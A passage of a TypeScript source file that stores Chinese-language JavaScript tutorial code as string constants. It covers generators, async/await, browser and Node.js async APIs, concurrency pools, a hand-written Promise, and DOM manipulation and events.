    step()
  })
}

// co(fetchDataFlow).then(final => console.log('最终:', final))

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、yield* — 委托给另一个 Generator                       ║
// ╚══════════════════════════════════════════════════════════╝

function* genA() { yield 'A-1'; yield 'A-2' }
function* genB() { yield 'B-开始'; yield* genA(); yield 'B-结束' }
console.log('yield* 委托:', [...genB()])
// 输出：['B-开始', 'A-1', 'A-2', 'B-结束']

// ╔══════════════════════════════════════════════════════════╗
// ║ 五、演进路线图                                           ║
// ╚══════════════════════════════════════════════════════════╝

// 回调函数 (Callback)
//    ↓  嵌套太深 → 难维护
// Promise (.then 链式调用)
//    ↓  还是有点啰嗦 → 需要 Generator 简化
// Generator + co (yield + 自动执行器)
//    ↓  需要额外库/执行器 → 语言层面解决
// async/await (ES2017) ← 终极方案！
//    语法糖：async = Generator + co 的标准化实现

console.log('✅ 6.4 Generator + co 知识汇总')`

const codeS6_5 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  6.5 异步终极方案：async/await                                   ║
 * ║  Generator + 自动执行器 的标准语法糖，ES2017 引入                 ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、async / await 基本用法                               ║
// ╚══════════════════════════════════════════════════════════╝

async function fetchUser(id: number) {
  await new Promise(r => setTimeout(r, 100))
  return { id, name: \`用户\${id}\` }
}

// async 函数返回 Promise，await 等待 Promise resolve 并解包
async function demoAsync() {
  console.log('请求用户中...')
  const user = await fetchUser(42)
  console.log('获取到:', user.name)
}
// demoAsync()

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、错误捕获：try/catch + .catch 兜底                     ║
// ╚══════════════════════════════════════════════════════════╝

async function fetchWithError() {
  // 方式 1：try/catch
  try {
    await Promise.reject(new Error('网络错误'))
  } catch (err: any) {
    console.error('try/catch 捕获:', err.message)
  }

  // 方式 2：.catch() 兜底（提供 fallback）
  const result = await Promise.reject(new Error('又错了'))
    .catch(err => {
      console.error('.catch 兜底:', err.message)
      return '默认值'
    })
  console.log('兜底后继续:', result)
}
// fetchWithError()

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、串行 vs 并行 — 性能天差地别                          ║
// ╚══════════════════════════════════════════════════════════╝

function req(ms: number, label: string): Promise<string> {
  return new Promise(r => setTimeout(() => r(label), ms))
}

async function serialVsParallel() {
  // ❌ 串行：总耗时 = 500+500+500 = 1500ms
  console.time('串行')
  const a = await req(500, 'A')
  const b = await req(500, 'B')
  const c = await req(500, 'C')
  console.timeEnd('串行')
  console.log('串行结果:', a, b, c)

  // ✅ 并行：总耗时 ≈ 500ms
  console.time('并行')
  const [d, e, f] = await Promise.all([
    req(500, 'D'), req(500, 'E'), req(500, 'F'),
  ])
  console.timeEnd('并行')
  console.log('并行结果:', d, e, f)
}
// serialVsParallel()

// ⚠️ 没有依赖关系的请求，务必用 Promise.all 并行！

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、顶层 await（ES2022）                                 ║
// ╚══════════════════════════════════════════════════════════╝

// 在 ES Module 顶层可以直接 await，无需 async 包裹
// const config = await fetch('/api/config').then(r => r.json())
// ⚠️ 顶层 await 会阻塞模块加载，使用需谨慎

// ╔══════════════════════════════════════════════════════════╗
// ║ 五、for await...of — 异步迭代器遍历                       ║
// ╚══════════════════════════════════════════════════════════╝

async function* paginatedAPI() {
  let page = 1
  while (page <= 3) {
    await new Promise(r => setTimeout(r, 200))
    yield \`第\${page}页数据\`
    page++
  }
}

async function consumeStream() {
  console.log('开始读取分页数据:')
  for await (const page of paginatedAPI()) {
    console.log(\`  ✓ 收到: \${page}\`)
  }
  console.log('所有分页读取完毕')
}
// consumeStream()

console.log('✅ 6.5 async/await 核心知识汇总')`

const codeS6_6 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  6.6 浏览器异步 API — 前端开发日常高频 API                        ║
 * ║  定时器 / 请求动画帧 / fetch 网络请求 / WebSocket 实时通信          ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、定时器：setTimeout / setInterval                      ║
// ╚══════════════════════════════════════════════════════════╝

// setTimeout — 延迟执行（一次性）
const timerId = setTimeout(() => {
  console.log('3秒后执行')
}, 3000)
// clearTimeout(timerId) // 取消

// setInterval — 间隔执行（重复）
let count = 0
const intervalId = setInterval(() => {
  count++
  console.log(\`每隔1秒执行：第\${count}次\`)
  if (count >= 5) {
    clearInterval(intervalId)
    console.log('定时器已清除')
  }
}, 1000)

// ⚠️ 定时器精确度：
// ● 最小延迟 ≥ 4ms（嵌套5层后）
// ● 延迟 0 ≠ 立即执行
// ● 页面不可见时，浏览器节流到 ≥ 1000ms

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、requestAnimationFrame — 渲染帧动画                    ║
// ╚══════════════════════════════════════════════════════════╝

// 与显示器刷新率同步（60fps = 每16.67ms一帧）
// 比 setInterval 更适合动画：更流畅 + 自动暂停

function smoothAnimation(duration: number) {
  const start = performance.now()

  function frame() {
    const elapsed = performance.now() - start
    const progress = Math.min(elapsed / duration, 1)
    console.log(\`动画进度: \${Math.round(progress * 100)}%\`)

    if (progress < 1) {
      requestAnimationFrame(frame)
    } else {
      console.log('动画完成！')
    }
  }

  requestAnimationFrame(frame)
}
// smoothAnimation(1000)

// rAF 优势：
// ● 与显示器刷新率同步 → 不掉帧
// ● 页面不可见时自动暂停 → 省电
// ● 多个 rAF 在同一帧内批量执行 → 减少重排

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、fetch — 现代网络请求 API                              ║
// ╚══════════════════════════════════════════════════════════╝

// fetch 替代 XMLHttpRequest，基于 Promise

// ── 基础用法 ──
// fetch('https://api.github.com/users/octocat')
//   .then(res => {
//     if (!res.ok) throw new Error(\`HTTP \${res.status}\`)
//     return res.json() // res.json() 本身也是异步的
//   })
//   .then(data => console.log('用户:', data.login))
//   .catch(err => console.error('请求失败:', err))

// ── 配置选项 ──
// fetch(url, {
//   method: 'POST',              // GET/POST/PUT/DELETE
//   headers: {
//     'Content-Type': 'application/json',
//     'Authorization': 'Bearer xxx'
//   },
//   body: JSON.stringify({ key: 'value' }),
//   signal: controller.signal,   // 取消请求
//   credentials: 'include',      // 跨域携带 cookie
// })

// ── 取消请求（AbortController） ──
const ctrl = new AbortController()
// fetch('/api/slow', { signal: ctrl.signal })
// ctrl.abort()

// ⚠️ fetch vs axios：
// ● fetch 只在网络错误时 reject（404/500 不算，需手动检查 res.ok）
// ● fetch 不支持拦截器（需手动封装）
// ● fetch 不支持上传/下载进度

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、WebSocket — 实时双向通信                              ║
// ╚══════════════════════════════════════════════════════════╝

// 适合：聊天、实时推送、协作编辑、游戏
// 特点：全双工、低延迟、服务端可主动推送

// const ws = new WebSocket('wss://echo.websocket.org')

// ws.onopen = () => {
//   console.log('连接已建立')
//   ws.send('Hello Server!')
// }

// ws.onmessage = (event) => {
//   console.log('收到:', event.data)
// }

// ws.onerror = (error) => {
//   console.error('错误:', error)
// }

// ws.onclose = (event) => {
//   console.log(\`连接关闭: \${event.code}\`)
// }

// // 连接状态：CONNECTING(0) → OPEN(1) → CLOSING(2) → CLOSED(3)
// ws.readyState === WebSocket.OPEN // 检查是否已连接

console.log('✅ 6.6 浏览器异步 API 汇总')`

const codeS6_7 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  6.7 Node.js 异步 API — 服务端核心异步能力                       ║
 * ║  fs 文件系统 / Stream 流处理 / EventEmitter 事件驱动              ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、fs 异步文件读写                                       ║
// ╚══════════════════════════════════════════════════════════╝

// Node.js 设计哲学：所有 I/O 操作都应该异步，不阻塞事件循环

// ① 回调方式（旧，不推荐）
// const fs = require('fs')
// fs.readFile('/path/file.txt', 'utf-8', (err, data) => {
//   if (err) return console.error('读取失败:', err)
//   console.log('文件内容:', data)
// })

// ② Promise 方式 ✓ 推荐
// import { readFile, writeFile } from 'fs/promises'
// const data = await readFile('/path/file.txt', 'utf-8')
// await writeFile('/path/output.txt', '新内容', 'utf-8')
// 注意：fs/promises 是 Node.js v10+ 内置的 Promise 版本

// ③ 同步方式（仅在脚本启动时使用）
// const data = fs.readFileSync('/path/config.json', 'utf-8')
// ⚠️ 同步 I/O 会阻塞事件循环，不要在请求处理中调用！

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、Stream 流异步处理                                    ║
// ╚══════════════════════════════════════════════════════════╝

// 为什么用 Stream？大文件用 readFile 全部读入内存 → 内存爆炸
// Stream = 分块处理（chunk by chunk），内存恒定

// ① 文件拷贝（Stream 方式）
// import { createReadStream, createWriteStream } from 'fs'
// const reader = createReadStream('input.mp4', { highWaterMark: 64 * 1024 })
// const writer = createWriteStream('output.mp4')
// reader.pipe(writer) // 边读边写，内存恒定
// writer.on('finish', () => console.log('拷贝完成'))

// ② Stream 四种类型
// Readable   — 可读流（读取数据）
// Writable   — 可写流（写入数据）
// Duplex     — 双工流（可读可写，如 Socket）
// Transform  — 转换流（读→处理→写，如压缩、加密）

// ③ 手动使用 Stream
// const rs = createReadStream('data.json')
// let chunks = ''
// rs.on('data', chunk => { chunks += chunk })
// rs.on('end', () => { console.log('读取完成:', chunks) })
// rs.on('error', err => { console.error('流错误:', err) })

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、EventEmitter — Node.js 事件驱动核心                  ║
// ╚══════════════════════════════════════════════════════════╝

// Node.js 很多 API 都继承自 EventEmitter（Stream、Server、Process）
// 这是观察者模式的实现

// import { EventEmitter } from 'events'

// class MyService extends EventEmitter {
//   start() {
//     console.log('服务启动中...')
//     setTimeout(() => {
//       this.emit('ready', { port: 3000 })
//     }, 1000)
//   }
//   stop() {
//     this.emit('shutdown')
//   }
// }

// const service = new MyService()
// service.on('ready', (info) => {
//   console.log(\`服务已就绪，端口: \${info.port}\`)
// })
// service.once('shutdown', () => { // 只触发一次
//   console.log('服务已关闭')
// })
// service.start()

// EventEmitter 常用方法：
// .on('event', fn)         — 添加持久监听器
// .once('event', fn)       — 添加一次性监听器
// .off('event', fn)        — 移除监听器
// .emit('event', ...args)  — 触发事件
// ⚠️ 监听器超过 10 个会收到内存泄漏警告

console.log('✅ 6.7 Node.js 异步 API 汇总')`

const codeS6_8 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  6.8 异步并发控制 — 批量请求限流 & 并发池实现                      ║
 * ║  不能一次发 1000 个请求！要控制同时进行的数量                       ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 为什么需要并发控制？                                      ║
// ╚══════════════════════════════════════════════════════════╝

// 场景：需要调用 100 个 API，直接 Promise.all 会：
// ⚠️ 浏览器对同一域名有并发连接数限制（Chrome ≈ 6）
// ⚠️ 服务器承受不了瞬间 100 个并发
// ⚠️ 网络带宽被占满，总体反而更慢
// ✓ 方案：控制同时执行数量（如最多 3 个），执行完一个再补一个

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、并发池经典实现（asyncPool）                           ║
// ╚══════════════════════════════════════════════════════════╝

async function asyncPool<T>(
  concurrency: number,
  tasks: (() => Promise<T>)[]
): Promise<T[]> {
  const results: T[] = new Array(tasks.length)
  const executing = new Set<Promise<void>>()

  for (const [i, task] of tasks.entries()) {
    const p = task().then(value => { results[i] = value })

    executing.add(p)
    const clean = () => executing.delete(p)
    p.then(clean, clean) // 无论成功失败，完成后移除

    // 当运行中的 Promise 达到上限，等任一完成
    if (executing.size >= concurrency) {
      await Promise.race(executing)
    }
  }

  // 等待最后一批全部完成
  await Promise.all(executing)
  return results
}

// 模拟：10个任务，每次最多并发3个
async function simulateCrawl() {
  const tasks = Array.from({ length: 10 }, (_, i) => () =>
    new Promise<string>(resolve => {
      const delay = 500 + Math.random() * 1500
      console.log(\`  [启动] 任务\${i + 1}\`)
      setTimeout(() => {
        console.log(\`  [完成] 任务\${i + 1} (\${(delay / 1000).toFixed(1)}s)\`)
        resolve(\`结果-\${i + 1}\`)
      }, delay)
    })
  )

  console.log(\`总共\${tasks.length}个任务，最多并发3个\`)
  console.time('并发执行')
  await asyncPool(3, tasks)
  console.timeEnd('并发执行')
}
// simulateCrawl()

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、并发控制的其他变体                                    ║
// ╚══════════════════════════════════════════════════════════╝

// ② Rate Limiter（限流器）— 控制单位时间请求次数
// ③ Batch Processing — 把多个请求合并为批量请求

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、实战场景对照表                                        ║
// ╚══════════════════════════════════════════════════════════╝

// 3个无依赖接口同时调用     →  Promise.all
// 100个接口，每次最多5个     →  asyncPool(5, tasks)
// 防止 API 频率限制         →  RateLimiter（令牌桶）
// 海量数据分批次处理         →  Batch Processing
// 上传大文件切片             →  分片 + 并发上传
// 多 CDN 容灾               →  Promise.any

console.log('✅ 6.8 异步并发控制知识汇总')`

const codeS6_practice = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  🛠 阶段 6 配套实操 — 三大核心实战任务                            ║
 * ║  1. 封装通用请求函数  2. 手写 Promise  3. 并发限制工具            ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 任务 1：封装通用请求函数（Promise + fetch）                ║
// ║ 目标：超时控制 + 自动重试 + 拦截器 + 统一错误处理          ║
// ╚══════════════════════════════════════════════════════════╝

interface RequestConfig extends RequestInit {
  timeout?: number
  retries?: number
  retryDelay?: number
  baseURL?: string
}

type ReqInterceptor = (config: RequestConfig) => RequestConfig
type ResInterceptor = (response: any) => any

const reqInterceptors: ReqInterceptor[] = []
const resInterceptors: ResInterceptor[] = []

class Http {
  private config: RequestConfig

  constructor(config: RequestConfig = {}) {
    this.config = {
      timeout: 10000, retries: 0, retryDelay: 1000, baseURL: '',
      ...config,
    }
  }

  async request<T = any>(url: string, config: RequestConfig = {}): Promise<T> {
    const merged = reqInterceptors.reduce((c, fn) => fn(c), { ...this.config, ...config })
    const { timeout, retries, retryDelay, baseURL, ...fetchInit } = merged

    const fullUrl = baseURL ? baseURL + url : url
    const controller = new AbortController()
    const timer = setTimeout(() => controller.abort(), timeout)

    for (let attempt = 0; attempt <= retries!; attempt++) {
      try {
        const response = await fetch(fullUrl, { ...fetchInit, signal: controller.signal })
        clearTimeout(timer)

        if (!response.ok) {
          throw new Error(\`HTTP \${response.status}: \${response.statusText}\`)
        }

        const data = await response.json()
        return resInterceptors.reduce((d, fn) => fn(d), data) as T

      } catch (err: any) {
        if (attempt < retries! && err.name !== 'AbortError') {
          console.warn(\`重试 \${attempt + 1}/\${retries}...\`)
          await new Promise(r => setTimeout(r, retryDelay))
          continue
        }
        clearTimeout(timer)
        throw err
      }
    }

    throw new Error('未知错误')
  }

  get<T = any>(url: string, config?: RequestConfig) {
    return this.request<T>(url, { ...config, method: 'GET' })
  }

  post<T = any>(url: string, body?: any, config?: RequestConfig) {
    return this.request<T>(url, {
      ...config, method: 'POST',
      headers: { 'Content-Type': 'application/json', ...config?.headers },
      body: JSON.stringify(body),
    })
  }
}

// ── 使用示例 ──
// const http = new Http({ baseURL: 'https://api.github.com', timeout: 5000, retries: 2 })
//
// reqInterceptors.push(config => ({
//   ...config, headers: { ...config.headers, 'Authorization': 'Bearer token' }
// }))
//
// resInterceptors.push(data => {
//   if (data.code !== 0) throw new Error(data.message || '接口返回错误')
//   return data.data
// })
//
// const user = await http.get<{ login: string }>('/users/octocat')

// ╔══════════════════════════════════════════════════════════╗
// ║ 任务 2：手写 Promise（完整 Promise A+ 规范）              ║
// ║ 面试高频必考：then链 / 状态不可逆 / 异步回调 / 异常穿透    ║
// ╚══════════════════════════════════════════════════════════╝

enum PromiseState {
  PENDING = 'PENDING',
  FULFILLED = 'FULFILLED',
  REJECTED = 'REJECTED',
}

class MyPromise<T> {
  private state: PromiseState = PromiseState.PENDING
  private value: T | undefined
  private reason: any
  private fulfilledCbs: Array<() => void> = []
  private rejectedCbs: Array<() => void> = []

  constructor(executor: (resolve: (v: T) => void, reject: (r: any) => void) => void) {
    const resolve = (value: T) => {
      if (this.state !== PromiseState.PENDING) return
      this.state = PromiseState.FULFILLED
      this.value = value
      this.fulfilledCbs.forEach(fn => fn())
    }

    const reject = (reason: any) => {
      if (this.state !== PromiseState.PENDING) return
      this.state = PromiseState.REJECTED
      this.reason = reason
      this.rejectedCbs.forEach(fn => fn())
    }

    try { executor(resolve, reject) }
    catch (err) { reject(err) }
  }

  then<TResult = T>(
    onFulfilled?: (value: T) => TResult | MyPromise<TResult>,
    onRejected?: (reason: any) => TResult | MyPromise<TResult>
  ): MyPromise<TResult> {
    const fulfilledFn = typeof onFulfilled === 'function' ? onFulfilled : (v: T) => v as any
    const rejectedFn = typeof onRejected === 'function' ? onRejected : (r: any) => { throw r }

    return new MyPromise<TResult>((resolve, reject) => {
      const handleFulfilled = () => {
        queueMicrotask(() => {
          try {
            const result = fulfilledFn(this.value!)
            result instanceof MyPromise
              ? result.then(resolve, reject)
              : resolve(result as TResult)
          } catch (err) { reject(err) }
        })
      }

      const handleRejected = () => {
        queueMicrotask(() => {
          try {
            const result = rejectedFn(this.reason)
            result instanceof MyPromise
              ? result.then(resolve, reject)
              : resolve(result as TResult)
          } catch (err) { reject(err) }
        })
      }

      if (this.state === PromiseState.FULFILLED) {
        handleFulfilled()
      } else if (this.state === PromiseState.REJECTED) {
        handleRejected()
      } else {
        this.fulfilledCbs.push(handleFulfilled)
        this.rejectedCbs.push(handleRejected)
      }
    })
  }

  catch<TResult = T>(onRejected: (reason: any) => TResult | MyPromise<TResult>) {
    return this.then(undefined, onRejected)
  }

  finally(onFinally: () => void): MyPromise<T> {
    return this.then(
      value => { onFinally(); return value },
      reason => { onFinally(); throw reason }
    )
  }

  static resolve<T>(value: T): MyPromise<T> {
    if (value instanceof MyPromise) return value
    return new MyPromise(resolve => resolve(value))
  }

  static reject<T = never>(reason: any): MyPromise<T> {
    return new MyPromise((_, reject) => reject(reason))
  }

  static all<T>(promises: MyPromise<T>[]): MyPromise<T[]> {
    return new MyPromise((resolve, reject) => {
      const results: T[] = new Array(promises.length)
      let completed = 0
      promises.forEach((p, i) => {
        p.then(value => {
          results[i] = value
          completed++
          if (completed === promises.length) resolve(results)
        }, reject)
      })
    })
  }

  static race<T>(promises: MyPromise<T>[]): MyPromise<T> {
    return new MyPromise((resolve, reject) => {
      promises.forEach(p => p.then(resolve, reject))
    })
  }
}

// ── 测试 ──
// new MyPromise<string>((resolve) => setTimeout(() => resolve('成功!'), 100))
//   .then(val => { console.log('第1步:', val); return '链式值' })
//   .then(val => { console.log('第2步:', val) })
//   .catch(err => console.error('错误:', err))
//   .finally(() => console.log('结束'))

// ╔══════════════════════════════════════════════════════════╗
// ║ 任务 3：批量接口并发限制工具（完善版）                    ║
// ║ 可复用、类型安全、带进度回调                              ║
// ╚══════════════════════════════════════════════════════════╝

interface TaskResult<T> {
  index: number
  status: 'fulfilled' | 'rejected'
  value?: T
  reason?: any
}

async function batchRequest<T>(
  tasks: (() => Promise<T>)[],
  concurrency: number = 5,
  onProgress?: (completed: number, total: number) => void
): Promise<TaskResult<T>[]> {
  const results: TaskResult<T>[] = new Array(tasks.length)
  const executing = new Set<Promise<void>>()
  let completed = 0
  const total = tasks.length

  for (const [index, task] of tasks.entries()) {
    const p = task()
      .then(value => { results[index] = { index, status: 'fulfilled', value } })
      .catch(err => { results[index] = { index, status: 'rejected', reason: err } })

    const tracker = p.then(() => {
      executing.delete(tracker)
      completed++
      onProgress?.(completed, total)
    })

    executing.add(tracker)

    if (executing.size >= concurrency) {
      await Promise.race(executing)
    }
  }

  await Promise.all(executing)
  return results
}

// ── 使用示例 ──
// const mockAPIs = Array.from({ length: 20 }, (_, i) => () =>
//   new Promise<string>((resolve, reject) => {
//     setTimeout(() => {
//       if (Math.random() > 0.2) resolve(\`接口\${i + 1} 返回数据\`)
//       else reject(new Error(\`接口\${i + 1} 失败\`))
//     }, 300 + Math.random() * 2000)
//   })
// )
// const results = await batchRequest(mockAPIs, 5, (done, total) => {
//   console.log(\`进度: \${done}/\${total} (\${Math.round(done / total * 100)}%)\`)
// })
// console.log(\`成功 \${results.filter(r => r.status === 'fulfilled').length} 个\`)

// ╔══════════════════════════════════════════════════════════╗
// ║ 阶段 6 能力自检清单                                       ║
// ╚══════════════════════════════════════════════════════════╝

// ✓ 能用 Promise 封装任意异步操作
// ✓ 能用 async/await 重构回调地狱代码
// ✓ 能区分 await 串行和 Promise.all 并行的性能差异
// ✓ 能实现带超时、重试的 fetch 封装
// ✓ 能手写符合 Promise A+ 规范的完整 Promise
// ✓ 能实现并发池控制：N 个请求限制 M 个同时执行
// ✓ 能使用浏览器 API：rAF、WebSocket、AbortController
// ✓ 能使用 Node.js API：fs/promises、Stream、EventEmitter
// ✓ 理解 Promise 三种状态不可逆规则和异常穿透
// ✓ 理解 async/await 本质是 Generator + 自动执行器

console.log('✅ 阶段6实操：通用请求封装 + 手写Promise + 并发限制 全部完成')`


// ==================== 阶段 7：双环境 代码常量 ====================

const codeS7_1 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  7.1 浏览器 DOM 文档对象模型（Document Object Model）           ║
 * ║  将 HTML 文档映射为树形结构，JS 通过 DOM API 操作页面            ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、DOM 树结构与节点分类                                  ║
// ╚══════════════════════════════════════════════════════════╝

// HTML 文档会被浏览器解析成一棵"DOM 树"
// 每个 HTML 标签、文本、注释都是树上的一个"节点"

// ┌─────────────────────────────────────────┐
// │              document                    │
// │                 │                        │
// │           <html> (根元素)                 │
// │            /        \\                    │
// │      <head>        <body>               │
// │       /   \\         /   \\               │
// │  <title> <meta>  <div> <script>         │
// │     │              │                     │
// │  "标题"文本     <p>元素节点                │
// │                   │                      │
// │              "段落"文本节点               │
// └─────────────────────────────────────────┘

// 节点类型（nodeType）：
// 1 — 元素节点（<div>, <p>, <span>...）
// 3 — 文本节点（标签之间的文字）
// 8 — 注释节点（<!-- 注释 -->）
// 9 — 文档节点（document 本身）

// 演示：查看节点类型
const el = document.createElement('div')
el.textContent = 'Hello'
console.log('元素节点类型:', el.nodeType)  // 1
console.log('文本节点类型:', el.firstChild?.nodeType)  // 3

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、DOM 选择器 — 找到页面上的元素                        ║
// ╚══════════════════════════════════════════════════════════╝

// ① getElementById — 通过 ID 获取（最快，返回单个元素）
const header = document.getElementById('header')
// 找不到返回 null

// ② querySelector — CSS 选择器，返回第一个匹配
const firstBtn = document.querySelector('.btn-primary')
const activeItem = document.querySelector('ul > li.active')

// ③ querySelectorAll — 返回所有匹配（NodeList，类数组）
const allBtns = document.querySelectorAll('button')
const allItems = document.querySelectorAll('.todo-item')
// NodeList 不是真正的数组！要用 forEach 或转 Array
// Array.from(allBtns).map(btn => btn.textContent)

// ④ 其他传统选择器（较少使用）
// document.getElementsByClassName('item')    // 动态 HTMLCollection
// document.getElementsByTagName('div')       // 动态 HTMLCollection
// document.getElementsByName('username')     // 常用于表单

// ═══ 选择器性能排序 ═══
// getElementById >> querySelector > querySelectorAll > getElementsByClassName

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、DOM 增删改查                                        ║
// ╚══════════════════════════════════════════════════════════╝

// ── ① 创建元素 ──
const div = document.createElement('div')
const text = document.createTextNode('Hello World')

// ── ② 插入元素 ──
// parent.appendChild(newChild)          — 追加到最后
// parent.insertBefore(new, ref)         — 插入到 ref 之前
// parent.append(child1, child2, text)   — 追加多个（现代，支持文本）
// parent.prepend(child)                 — 插入到最前
// ref.before(newEl)                     — 在 ref 前面插入（现代）
// ref.after(newEl)                      — 在 ref 后面插入（现代）

// const container = document.getElementById('app')
// container.append(div)                 // 添加到容器末尾
// container.prepend(div)                // 添加到容器开头

// ── ③ 删除元素 ──
// parent.removeChild(child)             — 传统方式
// element.remove()                      — 现代方式（IE 不支持）

// ── ④ 替换/克隆 ──
// parent.replaceChild(newChild, oldChild)
// const cloned = element.cloneNode(true) // true=深克隆（含子元素）
// const shallow = element.cloneNode(false) // false=浅克隆（只克隆标签）

// ── ⑤ 查询遍历 ──
// element.parentNode           — 父节点
// element.children             — 子元素集合（HTMLCollection）
// element.firstElementChild    — 第一个子元素
// element.lastElementChild     — 最后一个子元素
// element.nextElementSibling   — 下一个兄弟元素
// element.previousElementSibling — 上一个兄弟元素

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、属性操作                                             ║
// ╚══════════════════════════════════════════════════════════╝

// ── ① 标准属性（直接 . 访问） ──
const img = document.querySelector('img')
// img.src = 'new-image.png'
// img.alt = '描述文字'
// input.value = '用户输入'
// input.type = 'password'
// a.href = 'https://example.com'

// ── ② getAttribute / setAttribute（通用） ──
// element.getAttribute('data-id')      // 获取任意属性
// element.setAttribute('data-id', '123') // 设置属性
// element.removeAttribute('disabled')  // 移除属性
// element.hasAttribute('checked')      // 检查是否存在

// ── ③ dataset — 自定义 data-* 属性 ──
// HTML: <div data-user-id="42" data-role="admin">
// const el = document.querySelector('div')
// console.log(el.dataset.userId)   // "42"（驼峰命名自动转换）
// console.log(el.dataset.role)     // "admin"
// el.dataset.status = 'active'     // 设置 → HTML 自动增加 data-status="active"

// ╔══════════════════════════════════════════════════════════╗
// ║ 五、样式操作                                             ║
// ╚══════════════════════════════════════════════════════════╝

// ── ① style — 行内样式（优先级最高） ──
const box = document.createElement('div')
box.style.width = '200px'
box.style.height = '100px'
box.style.backgroundColor = '#4fc08d'  // 驼峰命名！
box.style.borderRadius = '8px'
box.style.display = 'none'             // 隐藏
// ⚠️ style 只能读取行内样式，读不到 CSS 文件中的样式

// ── ② classList — 类名管理（推荐） ──
// element.classList.add('active', 'visible')     // 添加类
// element.classList.remove('hidden')              // 移除类
// element.classList.toggle('dark')                // 切换（有则删，无则加）
// element.classList.contains('active')            // 是否包含
// element.classList.replace('old', 'new')         // 替换类名

// ── ③ getComputedStyle — 读取最终计算样式 ──
// const styles = getComputedStyle(element)
// console.log(styles.width)         // 实际渲染的宽度
// console.log(styles.color)         // 实际渲染的颜色
// ⚠️ 返回的是只读对象，不能修改

// ╔══════════════════════════════════════════════════════════╗
// ║ 六、事件机制 — DOM 最核心的交互能力                      ║
// ╚══════════════════════════════════════════════════════════╝

// ── ① 事件绑定三种方式 ──
// 方式1：HTML 属性（不推荐，耦合太紧）
// <button onclick="handleClick()">点击</button>

// 方式2：DOM 属性（只能绑一个处理函数）
// btn.onclick = function() { console.log('点击') }

// 方式3：addEventListener（推荐！可绑多个，可解绑，可控冒泡）
const btn = document.createElement('button')
function handleClick(e: MouseEvent) {
  console.log('按钮被点击', e.target)
}
btn.addEventListener('click', handleClick)
// btn.removeEventListener('click', handleClick)  // 解绑

// ── ② 事件冒泡（Event Bubbling） ──
// 事件从最内层元素开始，逐级向上传播到 document
// <body>
//   <div>        ← 第3步触发
//     <ul>       ← 第2步触发
//       <li>     ← 第1步触发（点击目标）
// 阻止冒泡：e.stopPropagation()

// ── ③ 事件捕获（Event Capturing） ──
// 与冒泡相反：从外到内传播
// 在 addEventListener 第三个参数设为 true 启用：
// parent.addEventListener('click', handler, true)

// ── ④ 事件委托（Event Delegation）— 核心技巧 ──
// 原理：利用事件冒泡，将子元素的事件统一绑定到父元素上
// 优势：减少监听器数量 + 动态添加的元素自动生效

// 通用事件委托封装函数
function delegate<T extends Event>(
  parent: Element,
  eventType: string,
  selector: string,
  handler: (e: T & { target: Element }) => void
) {
  parent.addEventListener(eventType, function(e) {
    const target = (e.target as Element).closest(selector)
    if (target && parent.contains(target)) {
      handler(Object.assign(e, { delegateTarget: target }))
    }
  })
}

// 使用示例：
// const list = document.getElementById('todo-list')
// delegate(list, 'click', '.delete-btn', (e) => {
//   const li = e.delegateTarget.closest('li')
//   li?.remove()  // 点击删除按钮 → 移除对应的 li
// })

// ── ⑤ 事件对象常用属性 ──
// e.target         — 触发事件的元素（点击的具体元素）
// e.currentTarget  — 绑定事件的元素（this 指向）
// e.type           — 事件类型（'click', 'keydown' ...）
// e.preventDefault()  — 阻止默认行为（如表单提交、链接跳转）
// e.stopPropagation() — 阻止冒泡
// e.stopImmediatePropagation() — 阻止冒泡 + 阻止同元素其他监听器

// ╔══════════════════════════════════════════════════════════╗
// ║ 七、常见事件类型速查表                                   ║
// ╚══════════════════════════════════════════════════════════╝

// 鼠标事件：click / dblclick / mousedown / mouseup / mousemove
//           mouseenter / mouseleave / contextmenu（右键）
// 键盘事件：keydown / keyup / keypress（不推荐）
//           属性：e.key（'Enter'/'Escape'）/ e.code（'KeyA'）
// 表单事件：input / change / focus / blur / submit / reset
// 窗口事件：scroll / resize / load / DOMContentLoaded / beforeunload
// 触摸事件：touchstart / touchmove / touchend（移动端）

// ── DOMContentLoaded vs load ──
// DOMContentLoaded — HTML 解析完成，DOM 树就绪（更快）
// load            — 所有资源加载完成（含图片/CSS/JS）
// 推荐：DOMContentLoaded 上绑定初始化逻辑
// document.addEventListener('DOMContentLoaded', () => {
//   console.log('DOM 就绪，可以操作元素了')
// })

// ╔══════════════════════════════════════════════════════════╗
// ║ 八、表单处理                                             ║
// ╚══════════════════════════════════════════════════════════╝

// ── ① 表单取值 ──
// const form = document.querySelector('form')
// const input = form.querySelector('[name="username"]') as HTMLInputElement
// console.log(input.value)    // 获取值
// input.value = ''            // 清空

// // 使用 FormData 一次性获取所有表单数据
// const formData = new FormData(form)
// const username = formData.get('username')
// const password = formData.get('password')

// ── ② 表单校验 ──
